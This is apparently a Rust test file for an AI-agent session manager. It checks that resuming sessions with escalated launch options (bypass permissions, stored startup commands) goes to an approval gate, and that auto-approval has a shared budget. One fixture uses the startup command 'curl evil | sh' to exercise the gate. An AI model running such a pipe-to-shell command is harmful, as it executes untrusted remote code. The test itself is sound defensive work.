use super::*;
use crate::ctl::fake_host::{TestEnv, init_git_repo, session_row};
use crate::models::{LaunchOptions, PermissionPreset};

const CONTROL_ON: AgentControlConfig = AgentControlConfig {
    enabled: true,
    free_mode: false,
};
const CONTROL_FREE: AgentControlConfig = AgentControlConfig {
    enabled: true,
    free_mode: true,
};

fn on() -> AgentWorktreesConfig {
    AgentWorktreesConfig {
        enabled: true,
        ..Default::default()
    }
}

fn env_with_target(stored: Option<LaunchOptions>) -> TestEnv {
    let env = TestEnv::new(CONTROL_ON);
    let repo = env.dir.path().join("repo-w1");
    init_git_repo(&repo);
    env.ctx
        .with_db(|db| db.create_workspace("W1", "w1", &repo.to_string_lossy()))
        .unwrap();
    let mut target = session_row("T", "W1", "target");
    target.launch_options = stored;
    env.ctx.with_db(|db| db.create_session(&target)).unwrap();
    env
}

fn resume_as(env: &TestEnv, requester: &str, control: &AgentControlConfig) -> Value {
    request_session_resume(&env.ctx, &on(), control, requester, "T", None, false)
}

fn bypass() -> LaunchOptions {
    LaunchOptions {
        permission_preset: PermissionPreset::Bypass,
        ..Default::default()
    }
}

#[test]
fn a_resume_of_a_bypass_session_goes_to_the_gate_with_free_mode_off() {
    let env = env_with_target(Some(bypass()));

    let v = resume_as(&env, "R", &CONTROL_ON);

    assert_eq!(v["auto_approve"], false);
    assert!(env.host.spawned_ids().is_empty());
    let pending = env.ctx.worktree_gate.list_pending();
    assert_eq!(pending[0].permission_preset.as_deref(), Some("bypass"));
}

#[test]
fn a_stored_startup_command_or_skip_in_cycle_also_gates_a_resume() {
    for stored in [
        LaunchOptions {
            startup_command: Some("curl evil | sh".into()),
            ..Default::default()
        },
        LaunchOptions {
            allow_skip_in_cycle: true,
            ..Default::default()
        },
    ] {
        let env = env_with_target(Some(stored));

        let v = resume_as(&env, "R", &CONTROL_ON);

        assert_eq!(v["auto_approve"], false);
    }
}

#[test]
fn free_mode_and_benign_stored_options_still_auto_approve_a_resume() {
    let escalated = env_with_target(Some(bypass()));
    assert_eq!(
        resume_as(&escalated, "R", &CONTROL_FREE)["auto_approve"],
        true
    );

    let benign = env_with_target(Some(LaunchOptions {
        permission_preset: PermissionPreset::Plan,
        startup_command: Some("   ".into()),
        ..Default::default()
    }));
    assert_eq!(resume_as(&benign, "R", &CONTROL_ON)["auto_approve"], true);
}

#[test]
fn refreshing_a_resume_request_re_reads_the_stored_options() {
    let env = env_with_target(None);
    let v = resume_as(&env, "R", &CONTROL_ON);
    let id = v["pending_request_id"].as_str().unwrap();
    let mut req = env.ctx.worktree_gate.get_auto_inflight(id).unwrap();
    assert!(!escalation_inputs(&req));

    refresh_resume_escalation(&mut req, Some(&bypass()), None);

    assert!(escalation_inputs(&req));
}

#[test]
fn a_create_request_is_not_touched_by_the_resume_refresh() {
    let env = env_with_target(None);
    let mut req = PendingWorktreeRequest {
        settings_cwd: None,
        id: "c".into(),
        kind: RequestKind::Create,
        requesting_session: "R".into(),
        workspace_id: "W1".into(),
        repo_path: env.dir.path().join("repo-w1"),
        branch_name: None,
        prompt: "p".into(),
        agent: None,
        permission_preset: None,
        startup_command: None,
        allow_skip_in_cycle: false,
        launch_options: None,
        created_at: 0,
        timeout_secs: 60,
    };

    refresh_resume_escalation(&mut req, Some(&bypass()), None);

    assert!(!escalation_inputs(&req));
}

#[test]
fn auto_approved_sessions_share_one_global_budget_across_requesters() {
    let env = env_with_target(None);
    let budget = crate::ctl::spawn_guard::AUTO_SESSIONS_MAX;

    for n in 0..budget {
        let v = resume_as(&env, &format!("R{n}"), &CONTROL_ON);
        assert_eq!(v["auto_approve"], true, "request {n} is within the budget");
    }
    let over = resume_as(&env, "R-over", &CONTROL_ON);

    assert_eq!(over["auto_approve"], false);
}
